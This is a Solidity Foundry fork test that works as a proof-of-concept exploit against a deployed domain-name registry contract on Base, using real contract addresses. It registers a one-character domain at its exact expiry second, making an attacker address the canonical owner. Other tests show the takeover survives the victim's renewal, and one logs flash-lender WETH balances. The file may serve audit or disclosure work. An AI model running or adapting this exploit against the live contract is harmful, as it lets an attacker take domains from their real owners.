// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";

interface IERC721Like {
    function ownerOf(uint256) external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function transferFrom(address, address, uint256) external;
    function setApprovalForAll(address, bool) external;
}
interface IRegistry is IERC721Like {
    struct RegistryData { address owner; string domainName; uint16 lengthOfDomain; uint256 expirationDate; }
    function name() external view returns (string memory);
    function symbol() external view returns (string memory);
    function tld() external view returns (string memory);
    function tokenID() external view returns (uint256);
    function paused() external view returns (bool);
    function oracle() external view returns (address);
    function giftCard() external view returns (address);
    function domainLookup(string calldata) external view returns (uint256);
    function idToDomain(uint256) external view returns (string memory);
    function checkDomainStatus(uint256) external view returns (uint8);
    function registryLookupById(uint256) external view returns (RegistryData memory);
    function registryLookupByName(string calldata) external view returns (RegistryData memory);
    function priceToRegister(uint16) external view returns (uint256);
    function priceToRenew(uint16) external view returns (uint256);
    function getOraclePrice() external view returns (uint256);
    function registerDomains(address[] calldata, string[] calldata, uint256[] calldata, address, uint256) external payable;
    function renewDomain(uint256, uint256) external payable;
    function hasRole(bytes32, address) external view returns (bool);
    function DEFAULT_ADMIN_ROLE() external view returns (bytes32);
    function MAINTAINER_ROLE() external view returns (bytes32);
}
interface ILenders {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
contract EX420ForkTest is Test {
    address constant REG = 0x55B867a955e4384bcAc03eF7F2E492F68016C152;
    address constant ORACLE = 0xc11eE6C94A86e18481d9206c29ECDd3B40C59898;
    address constant GIFT = 0xFb2Cd41a8aeC89EFBb19575C6c48d872cE97A0A5;
    address constant DEPLOYER = 0x2C020c499FE84438724A028EA937D55C159A4990;
    address constant ATTACKER = address(0xA11CE);
    address constant WETH = 0x4200000000000000000000000000000000000006;
    uint256 constant PIN = 77432694;
    uint256 constant PIN_TS = 1798676914;
    string rpc = "https://base-rpc.publicnode.com";

    function setUp() public {
        vm.createSelectFork(rpc, PIN);
    }

    function test_pinned_state() public {
        IRegistry r = IRegistry(REG);
        require(keccak256(bytes(r.name())) == keccak256(bytes("ZNS Connect")), "name");
        require(keccak256(bytes(r.symbol())) == keccak256(bytes(".boss")), "symbol");
        require(keccak256(bytes(r.tld())) == keccak256(bytes("boss")), "tld");
        require(r.tokenID() == 3492, "tokenID");
        require(!r.paused(), "paused");
        require(r.oracle() == ORACLE, "oracle");
        require(r.giftCard() == GIFT, "giftCard");
        require(r.hasRole(r.DEFAULT_ADMIN_ROLE(), DEPLOYER), "deployer admin");
        require(r.hasRole(r.MAINTAINER_ROLE(), DEPLOYER), "deployer maintainer");
        require(!r.hasRole(r.DEFAULT_ADMIN_ROLE(), ATTACKER), "attacker admin");
        require(!r.hasRole(r.MAINTAINER_ROLE(), ATTACKER), "attacker maintainer");
        require(r.priceToRegister(1) == 1763341067285382, "price len1");
        require(r.getOraclePrice() == 2155000000000000000000, "zns oracle price");
        emit log_named_uint("tokenID", r.tokenID());
        emit log_named_uint("price_len1_wei", r.priceToRegister(1));
        emit log_named_uint("zns_oracle_eth_usd_1e18", r.getOraclePrice());
        // active 1-char targets
        for (uint256 i = 0; i < 4; i++) {
            uint256 tok = [uint256(2845), 3085, 3190, 3230][i];
            IRegistry.RegistryData memory rd = r.registryLookupById(tok);
            emit log_named_uint(string.concat("expiry_", vm.toString(tok)), rd.expirationDate);
            emit log_named_address(string.concat("owner_", vm.toString(tok)), rd.owner);
            require(r.checkDomainStatus(tok) == 1, "status not registered");
        }
    }

    function test_boundary_exact_expiry_takeover() public {
        IRegistry r = IRegistry(REG);
        uint256 tok = 3085;
        string memory name = r.idToDomain(tok);
        require(keccak256(bytes(name)) == keccak256(bytes("t")), "not t");
        IRegistry.RegistryData memory rd = r.registryLookupById(tok);
        address victim = rd.owner;
        uint256 exp = rd.expirationDate;
        uint256 price = r.priceToRegister(1);
        vm.warp(exp);
        require(r.checkDomainStatus(tok) == 0, "status at boundary not AVAILABLE");
        address[] memory owners = new address[](1); owners[0] = ATTACKER;
        string[] memory names = new string[](1); names[0] = name;
        uint256[] memory expiries = new uint256[](1); expiries[0] = 1;
        vm.deal(ATTACKER, price);
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        r.registerDomains{value: price}(owners, names, expiries, address(0), 0);
        uint256 gasUsed = g0 - gasleft();
        uint256 newId = r.domainLookup(name);
        require(newId != tok, "new id not minted");
        require(r.ownerOf(newId) == ATTACKER, "attacker not owner");
        require(r.ownerOf(tok) == victim, "victim token changed");
        require(r.registryLookupByName(name).owner == ATTACKER, "canonical owner not hijacked");
        emit log_named_string("domain", name);
        emit log_named_address("victim", victim);
        emit log_named_uint("expiry", exp);
        emit log_named_uint("price_wei", price);
        emit log_named_uint("new_token_id", newId);
        emit log_named_uint("register_gas_used", gasUsed);
        emit log_named_address("canonical_owner_after", r.registryLookupByName(name).owner);
    }

    function test_expiry_minus_one_reverts() public {
        IRegistry r = IRegistry(REG);
        uint256 tok = 3085;
        string memory name = r.idToDomain(tok);
        uint256 exp = r.registryLookupById(tok).expirationDate;
        vm.warp(exp - 1);
        require(r.checkDomainStatus(tok) == 1, "should be REGISTERED");
        address[] memory owners = new address[](1); owners[0] = ATTACKER;
        string[] memory names = new string[](1); names[0] = name;
        uint256[] memory expiries = new uint256[](1); expiries[0] = 1;
        vm.deal(ATTACKER, r.priceToRegister(1) * 2);
        vm.prank(ATTACKER);
        (bool ok,) = REG.call(abi.encodeWithSignature("registerDomains(address[],string[],uint256[],address,uint256)", owners, names, expiries, address(0), uint256(0)));
        require(!ok, "registration succeeded before expiry");
    }

    function test_expiry_plus_one_reverts() public {
        IRegistry r = IRegistry(REG);
        uint256 tok = 3085;
        string memory name = r.idToDomain(tok);
        uint256 exp = r.registryLookupById(tok).expirationDate;
        vm.warp(exp + 1);
        require(r.checkDomainStatus(tok) == 2, "should be EXPIRED");
        address[] memory owners = new address[](1); owners[0] = ATTACKER;
        string[] memory names = new string[](1); names[0] = name;
        uint256[] memory expiries = new uint256[](1); expiries[0] = 1;
        vm.deal(ATTACKER, r.priceToRegister(1) * 2);
        vm.prank(ATTACKER);
        (bool ok,) = REG.call(abi.encodeWithSignature("registerDomains(address[],string[],uint256[],address,uint256)", owners, names, expiries, address(0), uint256(0)));
        require(!ok, "registration succeeded after expiry");
    }

    function test_duplicate_survives_victim_renewal() public {
        IRegistry r = IRegistry(REG);
        uint256 tok = 3085;
        string memory name = r.idToDomain(tok);
        IRegistry.RegistryData memory rd = r.registryLookupById(tok);
        address victim = rd.owner;
        uint256 exp = rd.expirationDate;
        uint256 price = r.priceToRegister(1);
        vm.warp(exp);
        address[] memory owners = new address[](1); owners[0] = ATTACKER;
        string[] memory names = new string[](1); names[0] = name;
        uint256[] memory expiries = new uint256[](1); expiries[0] = 1;
        vm.deal(ATTACKER, price);
        vm.prank(ATTACKER);
        r.registerDomains{value: price}(owners, names, expiries, address(0), 0);
        uint256 newId = r.domainLookup(name);
        vm.warp(exp + 1);
        uint256 renewPrice = r.priceToRenew(1);
        vm.deal(victim, renewPrice);
        vm.prank(victim);
        r.renewDomain{value: renewPrice}(tok, 1);
        require(r.ownerOf(tok) == victim, "victim lost old token");
        require(r.checkDomainStatus(tok) == 1, "victim token not restored");
        require(r.registryLookupByName(name).owner == ATTACKER, "canonical owner reverted");
        require(r.domainLookup(name) == newId, "domainLookup reverted");
    }

    function test_unprivileged_admin_reverts_and_lender_balances() public {
        uint256 regBal = REG.balance;
        (bool ok,) = REG.call(abi.encodeWithSignature("adminWithdraw()"));
        require(!ok, "adminWithdraw open");
        (bool ok2,) = REG.call(abi.encodeWithSignature("pause()"));
        require(!ok2, "pause open");
        require(REG.balance == regBal, "balance changed");
        emit log_named_uint("registry_eth_balance", REG.balance);
        emit log_named_uint("balancer_vault_weth", ILenders(WETH).balanceOf(0xBA12222222228d8Ba445958a75a0704d566BF2C8));
        emit log_named_uint("aave_base_pool_weth", ILenders(WETH).balanceOf(0xA238Dd80C259a72e81d7e4664a9801593F98d1c5));
        emit log_named_uint("weth_total_supply", ILenders(WETH).totalSupply());
    }
}
